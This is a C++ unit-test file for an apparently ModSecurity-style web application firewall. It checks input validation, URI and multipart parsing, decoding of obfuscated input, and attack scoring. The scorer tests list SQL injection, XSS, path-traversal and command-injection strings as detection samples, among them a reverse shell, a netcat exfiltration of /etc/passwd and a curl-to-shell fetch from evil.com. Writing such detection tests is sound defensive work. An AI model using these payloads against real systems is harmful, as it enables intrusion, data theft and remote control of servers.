/**
 * Copyright (c) 2024-2026 Stone Rhino and contributors.
 *
 * MIT License (http://opensource.org/licenses/MIT)
 *
 * Permission is hereby granted, free of charge, to any person obtaining a copy of this software and
 * associated documentation files (the "Software"), to deal in the Software without restriction,
 * including without limitation the rights to use, copy, modify, merge, publish, distribute,
 * sublicense, and/or sell copies of the Software, and to permit persons to whom the Software is
 * furnished to do so, subject to the following conditions:
 *
 * The above copyright notice and this permission notice shall be included in all copies or
 * substantial portions of the Software.
 *
 * THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR IMPLIED, INCLUDING BUT
 * NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND
 * NONINFRINGEMENT. IN NO EVENT SHALL THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM,
 * DAMAGES OR OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
 * OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.
 */
#include <forward_list>
#include <string>
#include <string_view>
#include <vector>

#include <gtest/gtest.h>

#include "common/auto_canonicalize.h"
#include "common/ragel/multi_part.h"
#include "common/ragel/query_param.h"
#include "common/semantic_scorer.h"
#include "engine.h"
#include "operator/rsub.h"
#include "operator/validate_utf8_encoding.h"
#include "operator/verify_cc.h"
#include "operator/verify_cpf.h"
#include "operator/verify_ssn.h"

namespace Wge {
namespace AccuracyAuditTest {

// ============================================================================
// 1. Operator Accuracy & Anti-Bypass Tests
// ============================================================================

TEST(AccuracyOperatorTest, ValidateUtf8EncodingStrictRfc3629) {
  Engine engine(spdlog::level::off);
  engine.init();
  auto tx = engine.makeTransaction();

  Operator::ValidateUtf8Encoding op("", false, "");
  auto isInvalid = [&](std::string_view sv) {
    Operator::OperatorBase::Results results;
    op.evaluate(*tx, Common::Variant(sv), results);
    EXPECT_FALSE(results.empty());
    return !results.empty() && results.front().matched_;
  };

  // Valid UTF-8 sequences must NOT match (matched == false).
  EXPECT_FALSE(isInvalid(""));
  EXPECT_FALSE(isInvalid("Hello, ASCII 123!"));
  EXPECT_FALSE(isInvalid(std::string_view("\xC2\xA2", 2)));         // U+00A2 cent sign
  EXPECT_FALSE(isInvalid(std::string_view("\xDF\xBF", 2)));         // U+07FF
  EXPECT_FALSE(isInvalid(std::string_view("\xE0\xA0\x80", 3)));     // U+0800
  EXPECT_FALSE(isInvalid(std::string_view("\xE2\x82\xAC", 3)));     // U+20AC euro
  EXPECT_FALSE(isInvalid(std::string_view("\xED\x9F\xBF", 3)));     // U+D7FF (before surrogates)
  EXPECT_FALSE(isInvalid(std::string_view("\xEE\x80\x80", 3)));     // U+E000 (after surrogates)
  EXPECT_FALSE(isInvalid(std::string_view("\xF0\x90\x80\x80", 4))); // U+10000
  EXPECT_FALSE(isInvalid(std::string_view("\xF0\x9F\x98\x80", 4))); // U+1F600 emoji
  EXPECT_FALSE(isInvalid(std::string_view("\xF4\x8F\xBF\xBF", 4))); // U+10FFFF max valid

  // Invalid UTF-8 sequences MUST match (matched == true).
  EXPECT_TRUE(isInvalid(std::string_view("\x80", 1)));             // Lone continuation
  EXPECT_TRUE(isInvalid(std::string_view("\xBF", 1)));             // Lone continuation
  EXPECT_TRUE(isInvalid(std::string_view("\xC0\xAF", 2)));         // Overlong '/'
  EXPECT_TRUE(isInvalid(std::string_view("\xC1\xBF", 2)));         // Overlong 2-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xE0\x80\xAF", 3)));     // Overlong 3-byte '/'
  EXPECT_TRUE(isInvalid(std::string_view("\xE0\x9F\xBF", 3)));     // Overlong 3-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xED\xA0\x80", 3)));     // UTF-16 high surrogate U+D800
  EXPECT_TRUE(isInvalid(std::string_view("\xED\xBF\xBF", 3)));     // UTF-16 low surrogate U+DFFF
  EXPECT_TRUE(isInvalid(std::string_view("\xF0\x80\x80\xAF", 4))); // Overlong 4-byte '/'
  EXPECT_TRUE(isInvalid(std::string_view("\xF0\x8F\xBF\xBF", 4))); // Overlong 4-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xF4\x90\x80\x80", 4))); // > U+10FFFF
  EXPECT_TRUE(isInvalid(std::string_view("\xF5\x80\x80\x80", 4))); // Illegal lead 0xF5
  EXPECT_TRUE(isInvalid(std::string_view("\xFF", 1)));             // Illegal byte 0xFF
  EXPECT_TRUE(isInvalid(std::string_view("\xC2", 1)));             // Truncated 2-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xE2\x82", 2)));         // Truncated 3-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xF0\x9F\x98", 3)));     // Truncated 4-byte
  EXPECT_TRUE(isInvalid(std::string_view("\xE2\x28\xA1", 3)));     // Bad continuation byte

  // End-to-end SecRule @validateUtf8Encoding integration.
  const std::string directive = R"(
    SecRuleEngine On
    SecRule ARGS:q "@validateUtf8Encoding" "id:1,phase:1,pass,setvar:tx.bad_utf8=1"
  )";
  Engine rule_engine(spdlog::level::off);
  auto res = rule_engine.load(directive);
  ASSERT_TRUE(res.has_value()) << res.error();
  rule_engine.init();

  {
    auto t = rule_engine.makeTransaction();
    t->processUri("/test?q=%c0%af", "GET", "1.1");
    t->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_TRUE(t->hasVariable("", "bad_utf8"));
  }
  {
    auto t = rule_engine.makeTransaction();
    t->processUri("/test?q=%e2%82%ac", "GET", "1.1");
    t->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_FALSE(t->hasVariable("", "bad_utf8"));
  }
}

TEST(AccuracyOperatorTest, VerifyCCVerifyCPFVerifySSNAndRsub) {
  Engine engine(spdlog::level::off);
  engine.init();
  auto tx = engine.makeTransaction();

  // VerifyCC: Luhn validation with and without regex.
  {
    Operator::VerifyCC cc_default("", false, "");
    auto eval = [&](const Operator::OperatorBase& op, std::string_view sv) {
      Operator::OperatorBase::Results r;
      op.evaluate(*tx, Common::Variant(sv), r);
      return !r.empty() && r.front().matched_;
    };

    EXPECT_TRUE(eval(cc_default, "card=4111-1111-1111-1111 ok"));
    EXPECT_TRUE(eval(cc_default, "5500 0000 0000 0004"));
    EXPECT_FALSE(eval(cc_default, "card=4111-1111-1111-1112 bad")); // Invalid Luhn
    EXPECT_FALSE(eval(cc_default, "123456789012"));                 // Too short
    EXPECT_FALSE(eval(cc_default, "4111111111111111123456"));       // 22-digit number

    Operator::VerifyCC cc_regex(R"(4[0-9]{15})", false, "");
    EXPECT_TRUE(eval(cc_regex, "pan:4111111111111111!"));
    EXPECT_FALSE(eval(cc_regex, "pan:5500000000000004!")); // Does not match Visa regex
  }

  // VerifyCPF: Brazilian CPF modulo-11 validation.
  {
    Operator::VerifyCPF cpf("", false, "");
    auto eval = [&](std::string_view sv) {
      Operator::OperatorBase::Results r;
      cpf.evaluate(*tx, Common::Variant(sv), r);
      return !r.empty() && r.front().matched_;
    };

    EXPECT_TRUE(eval("cpf=529.982.247-25"));
    EXPECT_TRUE(eval("cpf=52998224725"));
    EXPECT_FALSE(eval("cpf=529.982.247-26"));   // Invalid check digit
    EXPECT_FALSE(eval("cpf=111.111.111-11"));   // All identical digits
    EXPECT_FALSE(eval("cpf=00000000000"));      // All zeros
    EXPECT_FALSE(eval("id=9529982247251"));     // Embedded in 13-digit ID
  }

  // VerifySSN: US SSN SSA rules.
  {
    Operator::VerifySSN ssn("", false, "");
    auto eval = [&](std::string_view sv) {
      Operator::OperatorBase::Results r;
      ssn.evaluate(*tx, Common::Variant(sv), r);
      return !r.empty() && r.front().matched_;
    };

    EXPECT_TRUE(eval("ssn: 123-45-6789"));
    EXPECT_FALSE(eval("ssn: 000-45-6789")); // Area 000
    EXPECT_FALSE(eval("ssn: 666-45-6789")); // Area 666
    EXPECT_FALSE(eval("ssn: 900-45-6789")); // Area >= 900
    EXPECT_FALSE(eval("ssn: 123-00-6789")); // Group 00
    EXPECT_FALSE(eval("ssn: 123-45-0000")); // Serial 0000
    EXPECT_FALSE(eval("ssn: 078-05-1120")); // SSA-invalid Woolworth
    EXPECT_FALSE(eval("ssn: 219-09-9999")); // SSA-invalid advertising
  }

  // Rsub: single, global, custom delimiter, case-insensitive, malformed spec.
  {
    Operator::Rsub rsub_single("s/foo/bar/", false, "");
    Operator::OperatorBase::Results r;
    rsub_single.evaluate(*tx, Common::Variant(std::string_view("foo and foo")), r);
    ASSERT_FALSE(r.empty());
    EXPECT_TRUE(r.front().matched_);
    EXPECT_EQ(r.front().capture_, "bar and foo");

    Operator::Rsub rsub_global("s|secret|REDACTED|ig", false, "");
    r.clear();
    rsub_global.evaluate(*tx, Common::Variant(std::string_view("Secret and SECRET")), r);
    ASSERT_FALSE(r.empty());
    EXPECT_TRUE(r.front().matched_);
    EXPECT_EQ(r.front().capture_, "REDACTED and REDACTED");

    r.clear();
    rsub_global.evaluate(*tx, Common::Variant(std::string_view("no match here")), r);
    ASSERT_FALSE(r.empty());
    EXPECT_FALSE(r.front().matched_);

    Operator::Rsub rsub_bad("not-a-valid-spec", false, "");
    r.clear();
    rsub_bad.evaluate(*tx, Common::Variant(std::string_view("anything")), r);
    ASSERT_FALSE(r.empty());
    EXPECT_FALSE(r.front().matched_);
  }
}

// ============================================================================
// 2. URI Parser & Query Param Hardening Tests
// ============================================================================

TEST(AccuracyRagelTest, UriParserUppercaseSchemeAndMalformedFallbacks) {
  Engine engine(spdlog::level::off);
  engine.init();

  // Uppercase scheme must not bypass URI/query/basename extraction.
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "HTTP://evil.example/admin/login.php?cmd=id#top";
    tx->processUri(uri, "GET", "1.1");
    const auto& info = tx->getRequestLineInfo();
    EXPECT_EQ(info.uri_, "/admin/login.php?cmd=id");
    EXPECT_EQ(info.base_name_, "login.php");
    EXPECT_EQ(info.query_, "cmd=id");
  }

  // Scheme without path slash before query must still preserve query parameters.
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "https://example.com?attack=1";
    tx->processUri(uri, "GET", "1.1");
    const auto& info = tx->getRequestLineInfo();
    EXPECT_EQ(info.query_, "attack=1");
  }

  // Empty query and empty fragment must parse cleanly.
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/index.html?#";
    tx->processUri(uri, "GET", "1.1");
    const auto& info = tx->getRequestLineInfo();
    EXPECT_EQ(info.base_name_, "index.html");
    EXPECT_EQ(info.query_, "");
  }

  // OPTIONS * and empty URI must not crash or trigger UB.
  {
    auto tx = engine.makeTransaction();
    tx->processUri("*", "OPTIONS", "1.1");
    EXPECT_EQ(tx->getRequestLineInfo().uri_, "*");
  }
}

TEST(AccuracyRagelTest, QueryParamNullAndEdgeCases) {
  std::forward_list<std::string> storage;
  Common::Ragel::QueryParam qp;

  // Default-constructed empty string_view (data() == nullptr).
  qp.init(std::string_view{}, storage);
  EXPECT_TRUE(qp.get().empty());

  // Leading empty key, trailing empty value, and consecutive ampersands.
  qp.init("=orphan&k=&a=1&&b=2&", storage);
  const auto& linked = qp.getLinked();
  ASSERT_EQ(linked.size(), 4u);
  EXPECT_EQ(linked[0].first, "");
  EXPECT_EQ(linked[0].second, "orphan");
  EXPECT_EQ(linked[1].first, "k");
  EXPECT_EQ(linked[1].second, "");
  EXPECT_EQ(linked[2].first, "a");
  EXPECT_EQ(linked[2].second, "1");
  EXPECT_EQ(linked[3].first, "b");
  EXPECT_EQ(linked[3].second, "2");
}

TEST(AccuracyRagelTest, MultiPartNearBoundaryDoesNotSmuggleTrailingPayload) {
  Common::Ragel::MultiPart mp;
  const std::string body =
      "------WgeBound\r\n"
      "Content-Disposition: form-data; name=\"payload\"\r\n"
      "\r\n"
      "prefix\r\n"
      "------WgeBoundExtra\r\n"
      "UNION SELECT 1,2,3\r\n"
      "------WgeBound--";

  mp.init("multipart/form-data; boundary=----WgeBound", body, 10);
  EXPECT_FALSE(mp.getError().get(MultipartStrictError::ErrorType::MultipartStrictError));
  const auto& kv = mp.getNameValue();
  auto it = kv.find("payload");
  ASSERT_NE(it, kv.end());
  EXPECT_NE(it->second.find("------WgeBoundExtra"), std::string_view::npos);
  EXPECT_NE(it->second.find("UNION SELECT 1,2,3"), std::string_view::npos);
}

// ============================================================================
// 3. AutoCanonicalize Tests
// ============================================================================

TEST(AutoCanonicalizeTest, ZeroAllocFastPathAndNonDecodingTriggers) {
  const std::string plain = "Normal plain text 12345 with UTF-8 \xE2\x82\xAC";
  auto r1 = Common::AutoCanonicalize::canonicalize(plain);
  EXPECT_FALSE(r1.modified());
  EXPECT_EQ(r1.layers_decoded_, 0u);
  EXPECT_EQ(r1.flags_, Common::kCanonicalizeFlagNone);
  EXPECT_EQ(r1.view().data(), plain.data());
  EXPECT_EQ(r1.view(), plain);

  // Trigger characters present as literals without valid encodings still stay zero-alloc.
  const std::string lit = "50% discount & free shipping";
  auto r2 = Common::AutoCanonicalize::canonicalize(lit);
  EXPECT_FALSE(r2.modified());
  EXPECT_EQ(r2.layers_decoded_, 0u);
  EXPECT_EQ(r2.view().data(), lit.data());
}

TEST(AutoCanonicalizeTest, MultiLayerObfuscationAndBounds) {
  // Double URL encoding
  {
    auto r = Common::AutoCanonicalize::canonicalize("%252e%252e%252fetc%252fpasswd");
    EXPECT_TRUE(r.modified());
    EXPECT_EQ(r.view(), "../etc/passwd");
    EXPECT_EQ(r.layers_decoded_, 2u);
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagUrlDecoded));
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagMultiLayer));
  }

  // IIS %uXXXX + full-width ASCII homoglyph U+FF1C ('<') and U+FF1E ('>')
  {
    auto r = Common::AutoCanonicalize::canonicalize("%uff1cscript%uff1ealert(1)%u003c/script%u003e");
    EXPECT_EQ(r.view(), "<script>alert(1)</script>");
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagUnicodeUrlDecoded));
  }

  // Mixed URL + HTML numeric/named entities + backslash hex/unicode/CSS + NUL strip
  {
    auto r = Common::AutoCanonicalize::canonicalize("%26%23x3c%3Bimg%20onerror%3Dalert(1)%26gt%3B");
    EXPECT_EQ(r.view(), "<img onerror=alert(1)>");
    EXPECT_GE(r.layers_decoded_, 2u);
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagUrlDecoded));
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagHtmlEntityDecoded));
  }
  {
    auto r = Common::AutoCanonicalize::canonicalize(R"(\x3c\u0073cript\00003e\u{61}lert(1))");
    EXPECT_EQ(r.view(), "<script>alert(1)");
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagBackslashDecoded));
  }
  {
    const std::string nul_payload = std::string("sel") + std::string("\0", 1) + "ect%00&#0;";
    auto r = Common::AutoCanonicalize::canonicalize(nul_payload);
    EXPECT_EQ(r.view(), "select");
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagNullStripped));
  }

  // Depth limit hit on 5-layer nested encoding with max_depth=3
  {
    Common::CanonicalizeConfig cfg;
    cfg.max_depth = 3;
    auto r = Common::AutoCanonicalize::canonicalize("%252525253c", cfg);
    EXPECT_EQ(r.layers_decoded_, 3u);
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagDepthLimitHit));
  }

  // Output byte cap truncation + move safety
  {
    Common::CanonicalizeConfig cfg;
    cfg.max_output_bytes = 8;
    auto r = Common::AutoCanonicalize::canonicalize("%41%42%43%44%45%46%47%48%49%4A", cfg);
    EXPECT_TRUE(r.truncated_);
    EXPECT_TRUE(r.hasFlag(Common::kCanonicalizeFlagTruncated));
    EXPECT_EQ(r.view().size(), 8u);
    Common::CanonicalizeResult moved = std::move(r);
    EXPECT_EQ(moved.view(), "ABCDEFGH");
  }
}

// ============================================================================
// 4. SemanticScorer Tests (Benign FP Suppression vs Real Attack Recall)
// ============================================================================

TEST(SemanticScorerTest, BenignProseCodeAndAiPromptsStayLowScore) {
  const std::vector<std::string_view> benign_samples = {
      "Please select a plan from the menu",
      "1 + 1 = 2",
      "a < b and c > d",
      "Hello, my name is O'Brien and I don't like cats.",
      "std::vector<int> values = {1, 2, 3};",
      "Write a tutorial explaining how SELECT and FROM work, or how alert() works in JS.",
      "Check docs/guide.md for release 2.0 -- thanks!",
      "The ratio is 50% higher & better than last year.",
      "Can you update your profile and delete old drafts from the inbox?",
  };

  for (std::string_view sample : benign_samples) {
    auto res = Common::SemanticScorer::score(sample);
    EXPECT_LT(res.max_score, 25u) << "False positive on benign sample: " << sample
                                  << " (sqli=" << int(res.sqli.score)
                                  << ", xss=" << int(res.xss.score)
                                  << ", cmd=" << int(res.cmd_injection.score)
                                  << ", path=" << int(res.path_traversal.score) << ")";
  }
}

TEST(SemanticScorerTest, RealAttacksScoreHighWithExplainableEvidence) {
  // SQL Injection
  const std::vector<std::string_view> sqli_attacks = {
      "' UNION SELECT password FROM users--",
      "admin' OR '1'='1",
      "1; DROP TABLE users--",
      "1' UNION/**/ALL/**/SELECT table_name FROM information_schema.tables--",
      "1' AND SLEEP(5)--",
      "%2527%2520UNION%2520SELECT%2520password%2520FROM%2520users--",
  };
  for (std::string_view attack : sqli_attacks) {
    auto res = Common::SemanticScorer::score(attack);
    EXPECT_GE(res.sqli.score, 75u) << "Missed SQLi: " << attack;
    EXPECT_EQ(res.top_category, Common::ThreatCategory::Sqli) << "Wrong top category: " << attack;
    EXPECT_NE(res.sqli.signals_mask, 0u);
    EXPECT_FALSE(res.sqli.evidence_spans.empty());
  }

  // XSS
  const std::vector<std::string_view> xss_attacks = {
      "<img src=x onerror=alert(1)>",
      "<script>alert(document.cookie)</script>",
      "\"><svg/onload=confirm(1)>",
      "java\tscript:alert(1)",
      "%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E",
      "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
  };
  for (std::string_view attack : xss_attacks) {
    auto res = Common::SemanticScorer::score(attack);
    EXPECT_GE(res.xss.score, 75u) << "Missed XSS: " << attack;
    EXPECT_EQ(res.top_category, Common::ThreatCategory::Xss) << "Wrong top category: " << attack;
    EXPECT_NE(res.xss.signals_mask, 0u);
    EXPECT_FALSE(res.xss.evidence_spans.empty());
  }

  // OS Command Injection
  const std::vector<std::string_view> cmd_attacks = {
      "; cat /etc/passwd | nc 10.0.0.1 4444",
      "$(whoami)",
      "`cat /etc/shadow`",
      "127.0.0.1 && /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
      "foo;curl${IFS}http://evil.com/p.sh|sh",
  };
  for (std::string_view attack : cmd_attacks) {
    auto res = Common::SemanticScorer::score(attack);
    EXPECT_GE(res.cmd_injection.score, 75u) << "Missed CmdI: " << attack;
    EXPECT_EQ(res.top_category, Common::ThreatCategory::CmdInjection)
        << "Wrong top category: " << attack;
    EXPECT_NE(res.cmd_injection.signals_mask, 0u);
    EXPECT_FALSE(res.cmd_injection.evidence_spans.empty());
  }

  // Path Traversal / LFI
  const std::vector<std::string_view> path_attacks = {
      "..%2f..%2fetc/passwd",
      "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
      R"(..\..\windows\win.ini)",
      "..%c0%af..%c0%afetc/passwd",
      "php://filter/convert.base64-encode/resource=index.php",
      "../../etc/passwd%00.png",
  };
  for (std::string_view attack : path_attacks) {
    auto res = Common::SemanticScorer::score(attack);
    EXPECT_GE(res.path_traversal.score, 75u) << "Missed PathTraversal: " << attack;
    EXPECT_EQ(res.top_category, Common::ThreatCategory::PathTraversal)
        << "Wrong top category: " << attack;
    EXPECT_NE(res.path_traversal.signals_mask, 0u);
    EXPECT_FALSE(res.path_traversal.evidence_spans.empty());
  }
}

} // namespace AccuracyAuditTest
} // namespace Wge
